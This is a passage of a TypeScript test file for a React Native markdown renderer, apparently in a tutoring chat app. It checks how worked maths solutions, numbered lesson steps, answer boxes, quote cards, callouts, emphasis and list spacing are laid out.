    expect(flat(subheadings[2]!).color).toBe(lightTheme.assistantText);
    // …and every line of maths under it starts in one column, in part (a) and part (b) alike.
    const working = getAllByTestId("workout-body").slice(2);
    expect(working).toHaveLength(4);
    for (const body of working) {
      expect(flat(body).paddingLeft).toBe(WORK_INDENT);
      for (const line of within(body).getAllByTestId("workout-line")) {
        expect(flat(line).justifyContent).toBe("flex-start");
      }
    }
  });

  it("lays out a model's sections written with plain line breaks", async () => {
    // A model wrote one newline after each heading; its first line ran onto the heading.
    const content = [
      "**Given**",
      String.raw`$u = 0\ \text{m/s}$`,
      "",
      "**Constant acceleration**",
      String.raw`$a = \frac{v - u}{t}$`,
      "",
      "**Substitution**",
      String.raw`$a = \frac{27.78 - 0}{8}$`,
      String.raw`$a = 3.47\ \text{m/s}^2$`,
    ].join("\n");
    const { getAllByTestId } = await render(
      <MarkdownContent content={content} />,
    );
    expect(
      getAllByTestId("workout-heading").map((node) => node.props.children),
    ).toEqual(["Given"]);
    expect(
      getAllByTestId("workout-subheading").map((node) => node.props.children),
    ).toEqual(["Constant acceleration", "Substitution"]);
    expect(
      within(getAllByTestId("workout-body")[2]!).getAllByTestId("workout-line"),
    ).toHaveLength(2);
  });

  it("leaves a bold line over maths alone outside a worked reply", async () => {
    const content = ["**Constant acceleration**", "$v = u + at$"].join("\n");
    const { queryAllByTestId } = await render(
      <MarkdownContent content={content} />,
    );
    expect(queryAllByTestId("workout-section")).toHaveLength(0);
  });

  it("puts only the last line of a written-out answer in the box; the lines above are working", async () => {
    const content = [
      "**Answer**  ",
      String.raw`$R = \frac{20^2 \sin 60^\circ}{9.81}$  `,
      String.raw`$R = \frac{346.4}{9.81}$  `,
      String.raw`$R \approx 35.3\ \text{m}$`,
    ].join("\n");
    const { getByTestId } = await render(<MarkdownContent content={content} />);
    const body = getByTestId("workout-body");
    expect(within(body).getAllByTestId("workout-line")).toHaveLength(3);
    const box = getByTestId("workout-answer");
    expect(StyleSheet.flatten(box.props.style)).toMatchObject({
      backgroundColor: lightTheme.surface,
      borderWidth: 1,
      borderColor: lightTheme.borderStrong,
    });
    const boxed = within(box).getAllByTestId("workout-line");
    expect(boxed).toHaveLength(1);
    expect(boxed[0]).toHaveTextContent(/R ≈ 35\.3/);
    expect(box).not.toHaveTextContent(/346\.4/);
    expect(within(body).getByLabelText(/346\.4/)).toBeOnTheScreen();
  });

  it("keeps a sentence after the answer below the box", async () => {
    const content = "**Answer**  \n$x = 3$  \nOnly the positive root counts.";
    const { getByTestId } = await render(<MarkdownContent content={content} />);
    const box = getByTestId("workout-answer");
    expect(box).toHaveTextContent(/x = 3/);
    expect(box).not.toHaveTextContent(/positive root/);
  });

  it.each([
    ["**(a) Acceleration**", "a", "Acceleration"],
    ["**Part (b): Speed after 3 s**", "b", "Speed after 3 s"],
    ["**c) Distance in those 3 seconds**", "c", "Distance in those 3 seconds"],
  ])(
    "labels a part of a question in parts: %s",
    async (content, letter, title) => {
      const { getByTestId } = await render(
        <MarkdownContent content={content} />,
      );
      const part = getByTestId("workout-part");
      expect(within(part).getByText(letter)).toBeOnTheScreen();
      expect(
        within(getByTestId("workout-part-title")).getByText(title),
      ).toBeOnTheScreen();
    },
  );

  it.each([
    "**Important**",
    "**(a) Acceleration** is the rate of change of velocity.",
    "**(z) Not a part letter**",
  ])("keeps any other bold line ordinary: %s", async (content) => {
    const { queryByTestId } = await render(
      <MarkdownContent content={content} />,
    );
    expect(queryByTestId("workout-part")).toBeNull();
  });

  it("keeps an older one-line Given label in the ordinary renderer", async () => {
    const { queryByTestId } = await render(
      <MarkdownContent content={"**Given:** $2x + 3 = 11$"} />,
    );
    expect(queryByTestId("workout-section")).toBeNull();
  });

  it("draws no left rule on any Solution section or lesson step", async () => {
    const content = [
      "**Given**  \n$2x + 3 = 11$",
      "**Required**  \n$x$",
      "**Solution**",
      "**1. Subtract 3 from both sides** — Subtraction property of equality  \n$2x + 3 - 3 = 11 - 3$  \n$2x = 8$",
      "**Substitution**  \n$x = \\frac{8}{2}$",
      "**Answer**  \n$x = 4$",
    ].join("\n\n");
    const { getAllByTestId } = await render(<MarkdownContent content={content} />);
    const ruled = (node: { props: { style?: StyleProp<TextStyle> } }) =>
      StyleSheet.flatten(node.props.style)?.borderLeftWidth ?? 0;
    const bodies = getAllByTestId("workout-body");
    // Given and Required keep their rule.
    expect(ruled(bodies[0]!)).toBe(2);
    expect(ruled(bodies[1]!)).toBe(2);
    expect(getAllByTestId("lesson-step")).toHaveLength(1);
    for (const step of getAllByTestId("lesson-step")) {
      expect(ruled(step)).toBe(0);
    }
    for (const section of getAllByTestId("workout-section")) {
      expect(ruled(section)).toBe(0);
    }
    for (const body of bodies.slice(2)) {
      expect(ruled(body)).toBe(0);
    }
  });

  it("puts a lesson step number in a badge apart from the label", async () => {
    const { getByTestId, getByText } = await render(
      <MarkdownContent content={"**1. Divide both sides by 3**"} />,
    );
    expect(getByTestId("lesson-step")).toBeOnTheScreen();
    expect(getByText("1")).toBeOnTheScreen();
    expect(getByText("Divide both sides by 3")).toBeOnTheScreen();
  });

  it("renders fraction math natively inside a lesson-step label", async () => {
    const { getByTestId, queryByText } = await render(
      <MarkdownContent
        content={String.raw`**1. Add $\frac{5}{6}$ to both sides**`}
      />,
    );
    expect(getByTestId("lesson-step-label")).toBeOnTheScreen();
    expect(getByTestId("math-text-tall")).toBeOnTheScreen();
    expect(queryByText(/\\frac|\$/)).toBeNull();
  });

  it("does not show malformed bold delimiters around math prose", async () => {
    const { getByText, queryByText } = await render(
      <MarkdownContent content={String.raw`**Why not simply $x$: **`} />,
    );
    expect(getByText(/Why not simply/)).toBeOnTheScreen();
    expect(queryByText(/\*\*/)).toBeNull();
  });

  it("indents a lesson formula under the step label", async () => {
    const { getByTestId } = await render(
      <MarkdownContent content={"**2. Simplify**\n$x^2 = 1$"} />,
    );
    // The reason under the label; the maths in the one column every line of working starts in,
    // a step further in than the label.
    const step = StyleSheet.flatten(getByTestId("lesson-step-formula").props.style);
    const maths = StyleSheet.flatten(getByTestId("lesson-step-maths").props.style);
    expect(step.paddingLeft).toBe(STEP_LABEL_INSET);
    expect((step.paddingLeft as number) + (maths.paddingLeft as number)).toBe(WORK_INDENT);
    expect(WORK_INDENT).toBeGreaterThan(STEP_LABEL_INSET);
  });

  it.each([
    ["(addition property of equality)"],
    [": addition property of equality"],
    ["– addition property of equality"],
    ["- addition property of equality"],
  ])(
    "draws a model's step whose reason is set off as %s like the server's",
    async (reason) => {
      // A model wrote "(…)" where the server writes " — …": the heading, the reason and
      // the first equation ran into one paragraph (November 2026).
      const { getByTestId, getAllByTestId, queryByText } = await render(
        <MarkdownContent
          content={`**1. Add 3 to both sides** ${reason}\n$5x - 3 + 3 = 12 + 3$\n$5x = 15$`}
        />,
      );
      expect(getAllByTestId("lesson-step")).toHaveLength(1);
      expect(getByTestId("lesson-step-reason")).toHaveTextContent("addition property of equality");
      expect(getAllByTestId("lesson-step-maths")).toHaveLength(2);
      expect(queryByText(/[()]/)).toBeNull();
    },
  );

  it.each([
    ["one formula under a heading", "### 2. Divide every term by a\n\n$x^2 + \\frac{b}{a}x = 0$"],
    ["formulas one per line", "### 3. Simplify\n\n$x + 1 = 3$  \n$x = 2$."],
    ["a display block", "### 4. Isolate x\n\n$$x = \\frac{-b}{2a}$$"],
  ])("indents %s to the working column", async (_name, content) => {
    // A model's derivation drew its equations at the margin, flush with the headings.
    const view = await render(<MarkdownContent content={content} />);
    expect(JSON.stringify(view.toJSON())).toContain(`"paddingLeft":${WORK_INDENT}`);
  });

  it.each([
    ["a formula alone", "$120\\text{ m} \\div 20\\text{ s} = 6\\text{ m/s}$\n\n**Answer: 6 meters per second.**"],
    ["formulas one per line", "$x + 1 = 3$  \n$x = 2$."],
    ["a raised power alone", "$v^2 = 2as$"],
  ])("indents %s with a full-width View, never padding on the Text", async (_name, content) => {
    // On the S23 a paragraph Text with its own left padding measured 1 px wide: the formula
    // alone above its answer was invisible (2026-11-10). The View takes the indent.
    const view = await render(<MarkdownContent content={content} />);
    const host = view.getByTestId("md-working-paragraph");
    expect(StyleSheet.flatten(host.props.style)).toEqual({ alignSelf: "stretch", paddingLeft: WORK_INDENT });
    type Node = { type: string; props: { style?: StyleProp<TextStyle> }; children: unknown[] | null };
    const padded = (node: unknown): boolean => {
      if (Array.isArray(node)) return node.some(padded);
      if (!node || typeof node !== "object") return false;
      const { type, props, children } = node as Node;
      const pad = (StyleSheet.flatten(props.style)?.paddingLeft ?? 0) as number;
      return (type === "Text" && pad > 0) || padded(children);
    };
    expect(padded(view.toJSON())).toBe(false);
  });

  it.each([
    ["a sentence with maths in it", "Divide every term by $a$ to get $x$."],
    ["a formula in a list", "- $x = 2$\n- $y = 3$"],
  ])("leaves %s at the margin", async (_name, content) => {
    const view = await render(<MarkdownContent content={content} />);
    expect(JSON.stringify(view.toJSON())).not.toContain(`"paddingLeft":${WORK_INDENT}`);
  });

  it.each([
    ["formulas one per line", "$2x + 3 = 7$\n$x - 1 = 0$"],
    ["a display block", "Solve:\n\n$$x^2 = 4$$"],
  ])("never indents %s in the user's own sent message", async (_name, content) => {
    const view = await render(<MarkdownContent content={content} compact />);
    expect(JSON.stringify(view.toJSON())).not.toContain(`"paddingLeft":${WORK_INDENT}`);
  });

  it("indents a formula paragraph while it streams, so it never jumps when it settles", async () => {
    const view = await render(
      <MarkdownContent content={"### 1. Simplify\n\n$x + 1 = 3$"} streaming />,
    );
    expect(JSON.stringify(view.toJSON())).toContain(`"paddingLeft":${WORK_INDENT}`);
  });

  it("draws a step label's maths in the label's ink", async () => {
    const { getByTestId } = await render(
      <MarkdownContent content={"**2. Divide both sides by $a$**\n$x = \\frac{b}{a}$"} />,
    );
    const variable = within(getByTestId("lesson-step-label")).getAllByTestId("math-variable")[0]!;
    expect(StyleSheet.flatten(variable.props.style).color).toBe(lightTheme.assistantText);
  });

  it.each([
    ["its first equation on the heading line", "**1. Distribute**: $2(x+3)=14$\n$2x+6=14$"],
    ["a minus sign after the heading", "**1. Multiply both sides by** -1\n$x = 2$"],
  ])("keeps a step with %s as ordinary markdown, never a reason", async (_name, content) => {
    const { queryByTestId } = await render(<MarkdownContent content={content} />);
    expect(queryByTestId("lesson-step-reason")).toBeNull();
  });

  it.each([
    ["### 1. Start with the standard form", "1", "Start with the standard form"],
    ["## 2) Divide every term by a", "2", "Divide every term by a"],
    ["#### Step 3: Move the constant", "3", "Move the constant"],
  ])("draws a model's numbered heading %s with the server step's badge", async (heading, n, title) => {
    // The server's steps had a grey badge, a model's "### 1. …" a plain "1." (November 2026).
    const { getByTestId, getByText } = await render(<MarkdownContent content={heading} />);
    const step = getByTestId("step-heading");
    expect(step.props.accessibilityRole).toBe("header");
    expect(within(getByTestId("step-badge")).getByText(n)).toBeOnTheScreen();
    expect(getByText(title)).toBeOnTheScreen();
  });

  it("keeps the badge on a numbered heading that holds code, the code a chip", async () => {
    // "### 3. Filtering with `if`" drew as the library's plain "3. Filtering with if".
    const { getByTestId, getByText } = await render(
      <MarkdownContent content={"### 3. Filtering with `if`"} />,
    );
    expect(within(getByTestId("step-badge")).getByText("3")).toBeOnTheScreen();
    expect(getByText("Filtering with")).toBeOnTheScreen();
    expect(within(getByTestId("step-heading")).getByText("if")).toBeOnTheScreen();
  });

  it("draws a lesson's balance-sheet table, empty header cells and all", async () => {
    // Its divider got a cell for each non-empty header cell only, so the table showed as a
    // paragraph of pipes in "Teach me how to read a balance sheet".
    const table = [
      "| Assets | | Liabilities & Equity | |",
      "|---|---|---|---|",
      "| Cash | 40 | Accounts payable | 25 |",
    ].join("\n");
    const { queryByText, getByText } = await render(<MarkdownContent content={table} />);
    expect(queryByText(/\|/)).toBeNull();
    expect(getByText("Accounts payable")).toBeOnTheScreen();
  });

  it("draws a formula of words alone on its line without its dollars", async () => {
    const { queryByText, getByText } = await render(
      <MarkdownContent content={"They satisfy one rule:\n\n$Assets = Liabilities + Equity$\n\nAlways."} />,
    );
    expect(queryByText(/\$/)).toBeNull();
    expect(getByText("Assets = Liabilities + Equity")).toBeOnTheScreen();
  });

  it.each([
    ["a heading with no number", "### Start with the standard form"],
    ["a year", "### 2024 results"],
    ["a decimal section number", "### 3.5 Methods"],
    ["a heading with a link", "### 1. Read [the guide](https://example.com)"],
  ])("keeps the library's heading for %s", async (_name, heading) => {
    const { queryByTestId } = await render(<MarkdownContent content={heading} />);
    expect(queryByTestId("step-heading")).toBeNull();
  });

  it("keeps a step whose words after the heading are not a reason as ordinary markdown", async () => {
    const { queryByTestId } = await render(
      <MarkdownContent content={"**1. Add 3** (so both sides stay equal) then\n$x = 2$"} />,
    );
    expect(queryByTestId("lesson-step")).toBeNull();
  });

  it("stacks the both-sides line and the result under one numbered step", async () => {
    const { getAllByText, getAllByTestId, getByTestId } = await render(
      <MarkdownContent
        content={[
          "**1. Subtract 4 from both sides**  ",
          "$4 x + 4 - 4 = 0 - 4$  ",
          "$4 x = -4$",
        ].join("\n")}
      />,
    );
    expect(getAllByTestId("lesson-step")).toHaveLength(1);
    expect(getByTestId("lesson-step-formula")).toBeOnTheScreen();
    const fours = getAllByText("4");
    expect(
      fours.some((node) =>
        JSON.stringify(node.props.style).includes('"fontWeight":"700"'),
      ),
    ).toBe(true);
  });

  it("renders inline math natively inside a lesson-step reason", async () => {
    const { getByTestId, queryByText } = await render(
      <MarkdownContent
        content={String.raw`**1. Zero exponent law** — for nonzero $a$, $a^0=1$:
$x^0=1$`}
      />,
    );
    expect(getByTestId("lesson-step-reason")).toBeOnTheScreen();
    expect(queryByText(/\$a|\$x/)).toBeNull();
  });

  it("keeps the badge when a rule note is followed by several equation lines", async () => {
    // The hard breaks split the paragraph into textgroups; the step still reads as one.
    const { getAllByTestId } = await render(
      <MarkdownContent
        content={[
          "**1. Evaluate the power** — Exponent: $a^n$ is $a$ multiplied by itself $n$ times  ",
          "$5^{2} = 5 \\cdot 5$  ",
          "$= 25$  ",
          "$3 x^{2} + 25 = 25$",
          "",
          "**2. Subtract 25 from both sides** — Subtraction property of equality  ",
          "$3 x^{2} + 25 - 25 = 25 - 25$  ",
          "$3 x^{2} = 0$",
        ].join("\n")}
      />,
    );
    expect(getAllByTestId("lesson-step")).toHaveLength(2);
    expect(getAllByTestId("lesson-step-reason")).toHaveLength(2);
    expect(getAllByTestId("lesson-step-formula")).toHaveLength(2);
  });

  it("keeps the badge when the step label ends with maths", async () => {
    // Bold that ends in maths is unwrapped for prose, but not for a numbered step.
    const { getByTestId, queryByText } = await render(
      <MarkdownContent
        content={String.raw`**1. Power rule on $x^{3}$** — Power rule: $\frac{d}{dx} x^n = n x^{n-1}$
$\frac{d}{dx} x^{3} = 3 x^{2}$`}
      />,
    );
    expect(getByTestId("lesson-step")).toBeOnTheScreen();
    expect(getByTestId("lesson-step-reason")).toBeOnTheScreen();
    expect(queryByText(/\$/)).toBeNull();
  });

  it("preserves a link after a numbered bold paragraph", async () => {
    const { getByRole, queryByTestId } = await render(
      <MarkdownContent
        content={"**1. Resource** [docs](https://example.com/docs)"}
      />,
    );
    expect(queryByTestId("lesson-step")).toBeNull();
    expect(getByRole("link", { name: "docs" })).toBeOnTheScreen();
  });

  it.each(["**1. Result** $x^2$", "**1. Command** `pnpm test`"])(
    "leaves non-lesson inline content in the markdown renderer: %s",
    async (content) => {
      const { queryByTestId } = await render(
        <MarkdownContent content={content} />,
      );
      expect(queryByTestId("lesson-step")).toBeNull();
    },
  );

  it("renders a citation whose last line is — Name as a quote card", async () => {
    const { getByTestId, getByText } = await render(
      <MarkdownContent content={"> To be or not to be.\n> — Shakespeare"} />,
    );
    expect(getByTestId("quote-card")).toBeOnTheScreen();
    expect(getByText(/To be or not to be/)).toBeOnTheScreen();
    expect(getByText(/Shakespeare/)).toBeOnTheScreen();
  });

  it("renders a citation whose last line is -- Name as a quote card", async () => {
    const { getByTestId, getByText } = await render(
      <MarkdownContent
        content={"> We are such stuff as dreams are made on.\n> -- Prospero"}
      />,
    );
    expect(getByTestId("quote-card")).toBeOnTheScreen();
    expect(getByText(/dreams are made on/)).toBeOnTheScreen();
    expect(getByText("— Prospero")).toBeOnTheScreen();
  });

  it("keeps a cited quote inside its numbered list item", async () => {
    const { getAllByTestId, getByTestId, getByText, queryByTestId } =
      await render(
        <MarkdownContent
          content={
            "1. First point\n\n   > Stay hungry, stay foolish.\n   > — Steve Jobs\n\n2. Second point"
          }
        />,
      );
    const card = within(getByTestId("quote-card"));
    expect(card.getByText("— Steve Jobs")).toBeOnTheScreen();
    expect(card.getByText(/Stay hungry/)).toBeOnTheScreen();
    expect(getAllByTestId("quote-card")).toHaveLength(1);
    // A stray top-level quote holding only "— Steve Jobs" was the bug.
    expect(queryByTestId("indented-prose")).toBeNull();
    expect(getByText("Second point")).toBeOnTheScreen();
  });

  it("renders a Note inside a list item as a callout in that item", async () => {
    const { getByTestId, getByText, queryByTestId } = await render(
      <MarkdownContent
        content={"1. First point\n   > Note: check the units\n2. Second point"}
      />,
    );
    expect(
      within(getByTestId("callout-note")).getByText(/check the units/),
    ).toBeOnTheScreen();
    expect(queryByTestId("indented-prose")).toBeNull();
    expect(getByText("Second point")).toBeOnTheScreen();
  });

  it.each([
    ["an en dash", "> Stay hungry, stay foolish.\n> – Steve Jobs"],
    ["a hyphen", "> Stay hungry, stay foolish.\n> - Steve Jobs"],
  ])(
    "renders a quote closed by %s and a name as a quote card",
    async (_name, content) => {
      const { getByTestId, queryByTestId } = await render(
        <MarkdownContent content={content} />,
      );
      const card = within(getByTestId("quote-card"));
      expect(card.getByText("— Steve Jobs")).toBeOnTheScreen();
      expect(queryByTestId("md-list-bullet")).toBeNull();
    },
  );

  it.each([
    ["a bulleted list", "> Shopping:\n> - Eggs\n> - Milk"],
    ["an en dash list", "> Options:\n> – Fast\n> – Cheap"],
    ["a dialogue", "> — Are you coming?\n> — Yes."],
  ])(
    "keeps %s inside a quote as prose, not a quote card",
    async (_name, content) => {
      const { getByTestId, queryByTestId } = await render(
        <MarkdownContent content={content} />,
      );
      expect(getByTestId("indented-prose")).toBeOnTheScreen();
      expect(queryByTestId("quote-card")).toBeNull();
    },
  );

  it("renders a hint blockquote as indented prose, not a quote card", async () => {
    const { getByTestId, getByText, queryByTestId, toJSON } = await render(
      <MarkdownContent content={"> Hint: try the reciprocal"} />,
    );
    expect(getByText(/try the reciprocal/)).toBeOnTheScreen();
    expect(getByTestId("indented-prose")).toBeOnTheScreen();
    expect(queryByTestId("quote-card")).toBeNull();
    expect(queryByTestId("callout-note")).toBeNull();
    expect(JSON.stringify(toJSON())).not.toContain("lightbulb");
    expect(JSON.stringify(toJSON())).not.toContain("message-quote");
  });

  it("renders Warning and Note blockquotes as callouts", async () => {
    const { getByTestId, getByText, queryByTestId } = await render(
      <MarkdownContent
        content={"> Warning: hot surface\n\n> Note: check the units"}
      />,
    );
    expect(getByTestId("callout-warning")).toBeOnTheScreen();
    expect(getByTestId("callout-note")).toBeOnTheScreen();
    expect(getByText(/hot surface/)).toBeOnTheScreen();
    expect(getByText(/check the units/)).toBeOnTheScreen();
    expect(queryByTestId("quote-card")).toBeNull();
    expect(queryByTestId("indented-prose")).toBeNull();
  });

  it("does not render Tip as a card and shows no lightbulb", async () => {
    const { getByText, queryByTestId, toJSON } = await render(
      <MarkdownContent content={"> Tip: save your work"} />,
    );
    expect(getByText(/save your work/)).toBeOnTheScreen();
    expect(queryByTestId("callout-tip")).toBeNull();
    expect(queryByTestId("quote-card")).toBeNull();
    expect(JSON.stringify(toJSON())).not.toContain("lightbulb");

    const legacy = await render(
      <MarkdownContent content={"```tip\nsave a copy\n```"} />,
    );
    expect(legacy.getByText(/save a copy/)).toBeOnTheScreen();
    expect(JSON.stringify(legacy.toJSON())).not.toContain("lightbulb");
  });
});

describe("emphasis faces", () => {
  // The weight a word is drawn in: its own, or the nearest one around it.
  function weightOf(node: {
    props: { style?: StyleProp<TextStyle> };
    parent: unknown;
  }): TextStyle["fontWeight"] | undefined {
    let current: {
      props: { style?: StyleProp<TextStyle> };
      parent: unknown;
    } | null = node;
    while (current) {
      const weight = StyleSheet.flatten(current.props.style)?.fontWeight;
      if (weight) return weight;
      current = current.parent as typeof current;
    }
    return undefined;
  }

  it("draws *italic* in the system face's real italic", async () => {
    const { getByText } = await render(
      <MarkdownContent content="A *soft* word" />,
    );
    const leaf = getByText("soft");
    expect(StyleSheet.flatten(leaf.props.style)).toMatchObject({ fontStyle: "italic", fontWeight: "400" });
  });

  it("draws ***both*** with the bold italic file", async () => {
    const { getByText } = await render(
      <MarkdownContent content="A ***loud*** word" />,
    );
    expect(StyleSheet.flatten(getByText("loud").props.style)).toMatchObject({ fontStyle: "italic", fontWeight: "700" });
  });

  it("keeps **bold** bold inside a table cell", async () => {
    const md = "| Plan | Price |\n| --- | --- |\n| **Pro** | $5 |";
    const { getByText } = await render(<MarkdownContent content={md} />);
    expect(weightOf(getByText("Pro"))).toBe("700");
    expect(weightOf(getByText("$5"))).toBe("400");
  });
});

describe("reply rhythm", () => {
  it("drops the top margin of a heading that opens the reply", async () => {
    const { toJSON } = await render(
      <MarkdownContent content={"# Title\n\nBody text"} />,
    );
    const tree = toJSON() as { props: { style?: StyleProp<TextStyle> } } | null;
    const top = StyleSheet.flatten(tree?.props.style)?.marginTop;
    const heading = StyleSheet.flatten(
      makeMdStyles(lightTheme).heading1,
    )?.marginTop;
    expect(heading).toBeGreaterThan(0);
    expect(top).toBe(-(heading as number));
  });

  it("leaves a reply that opens with text where it is", async () => {
    const { toJSON } = await render(
      <MarkdownContent content={"Body text\n\n# Later"} />,
    );
    const tree = toJSON() as { props: { style?: StyleProp<TextStyle> } } | null;
    expect(StyleSheet.flatten(tree?.props.style)?.marginTop).toBeUndefined();
  });

  it("sizes inline code to the heading it sits in", async () => {
    const { getByText } = await render(
      <MarkdownContent content={"## Use `map` here"} />,
    );
    const size = StyleSheet.flatten(getByText("map").props.style)?.fontSize;
    expect(size).toBeGreaterThan(14);
  });

  it("draws a rule beside an ordinary blockquote", async () => {
    const { getByTestId } = await render(
      <MarkdownContent content={"> just an aside"} />,
    );
    const style = StyleSheet.flatten(getByTestId("indented-prose").props.style);
    expect(style.borderLeftWidth).toBeGreaterThan(0);
    expect(style.marginTop).toBe(0);
  });

  it("draws an ordinary blockquote with a visible rule and secondary ink at body size", async () => {
    const { getByTestId, getByText } = await render(
      <MarkdownContent
        content={
          "> An aside with **weight**, `code` and [a link](https://example.com)"
        }
      />,
    );
    const rule = StyleSheet.flatten(getByTestId("indented-prose").props.style);
    expect(rule.borderLeftWidth).toBe(3);
    expect(rule.borderLeftColor).toBe(lightTheme.textDisabled);
    const prose = StyleSheet.flatten(getByText("An aside with ").props.style);
    expect(prose.color).toBe(lightTheme.textSecondary);
    expect(prose.fontSize).toBe(Type.reading.fontSize);
    expect(StyleSheet.flatten(getByText("weight").props.style).color).toBe(
      lightTheme.textSecondary,
    );
    expect(StyleSheet.flatten(getByText("code").props.style).color).toBe(
      lightTheme.textSecondary,
    );
    // A link keeps its own look inside the quote: blue.
    expect(StyleSheet.flatten(getByText("a link").props.style).color).toBe(lightTheme.link);
  });

  it("outlines a quote card with a visible border and keeps its quote in body ink", async () => {
    const { getByTestId, getByText } = await render(
      <MarkdownContent content={"> To be or not to be.\n> — Shakespeare"} />,
    );
    const card = StyleSheet.flatten(getByTestId("quote-card").props.style);
    expect(card.borderWidth).toBe(1);
    expect(card.borderColor).toBe(lightTheme.border);
    expect(
      StyleSheet.flatten(getByText("To be or not to be.").props.style).color,
    ).toBe(lightTheme.assistantText);
  });
});

describe("list rhythm", () => {
  type Host = { parent?: unknown; props: { style?: StyleProp<TextStyle> } };
  /** The bottom margin of the list item that holds this marker. */
  function itemGap(marker: Host) {
    const item = marker.parent as Host;
    return StyleSheet.flatten(item.props.style)?.marginBottom ?? 0;
  }

  it("ends a list with the block gap alone", async () => {
    const { getAllByTestId } = await render(
      <MarkdownContent content={"- one\n- two\n- three\n\nAfter."} />,
    );
    const bullets = getAllByTestId("md-list-bullet");
    expect(bullets.map((bullet) => itemGap(bullet))).toEqual([
      Space.xs,
      Space.xs,
      0,
    ]);
    const list = bullets[0].parent as Host;
    expect(
      StyleSheet.flatten((list.parent as Host).props.style)?.marginBottom,
    ).toBe(PARAGRAPH_GAP);
  });

  it("ends a numbered list the same way", async () => {
    const { getByText } = await render(
      <MarkdownContent content={"1. one\n2. two\n3. three"} />,
    );
    expect(["1.", "2.", "3."].map((n) => itemGap(getByText(n)))).toEqual([
      Space.xs,
      Space.xs,
      0,
    ]);
  });

  it("ends a nested list flush and its group with the wider group gap", async () => {
    const { getAllByTestId } = await render(
      <MarkdownContent
        content={"- Parent\n  - child a\n  - child b\n- Last"}
      />,
    );
    // Parent (a group: the wider gap), child a (a member: the tight gap), child b
    // (nested, flush), then Last.
    expect(getAllByTestId("md-list-bullet").map((b) => itemGap(b))).toEqual([
      Space.md,
      Space.xxs,
      0,
      0,
    ]);
  });

  it("keeps a numbered group's members tighter than its main items", async () => {
    const { getAllByTestId, getByText } = await render(
      <MarkdownContent
        content={
          "1. **Natural** — the world\n    - **Physics**: matter\n    - **Chemistry**: substances\n2. **Formal** — logic\n3. **Applied** — use"
        }
      />,
    );
    const members = getAllByTestId("md-list-bullet").map((b) => itemGap(b));
    expect(members).toEqual([Space.xxs, 0]);
    expect(["1.", "2.", "3."].map((n) => itemGap(getByText(n)))).toEqual([
      Space.md,
      Space.xs,
      0,
    ]);
  });
});
